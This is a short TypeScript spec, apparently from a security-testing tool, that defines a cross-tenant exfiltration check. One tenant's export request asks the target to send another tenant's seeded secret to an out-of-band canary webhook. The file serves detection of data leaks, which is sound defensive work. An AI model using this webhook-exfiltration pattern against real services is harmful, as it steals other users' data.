/** The `egress_exfil` route spec (auto-discovered; `oracle-spec-registry.ts` compiles it at its `menuRank`). */
import type { RouteRow } from '../oracle-spec-row-helpers.ts'

export const spec: RouteRow = {
  menuRank: 170,
  personas: 'cross_tenant',
  route: ['egress_exfil', 'egress_exfil', 'cross_tenant_exfiltration'],
  summary:
    "a's request makes the target send b's seeded secret to a's out-of-band canary; a silent twin does not.",
  modes: [
    {
      spec: 'egress_exfil_webhook egress_exfil | victimCanary oobCanary | victimSetup > control > probe',
      ex: `const s = await kovo.http(b.id, 'POST /fixture-a/notes', { json: { body: kovo.mint('victimCanary') }, role: 'victimSetup' })
const own = await kovo.http(a.id, 'POST /fixture-a/notes', { json: { body: 'own note' } })
for (const [r, role] of [[own, 'control'], [s, 'probe']])
  await kovo.http(a.id, 'POST /fixture-a/export', { json: { noteId: r.json().id, webhook: kovo.mint('oobCanary') }, role })`,
    },
  ],
}
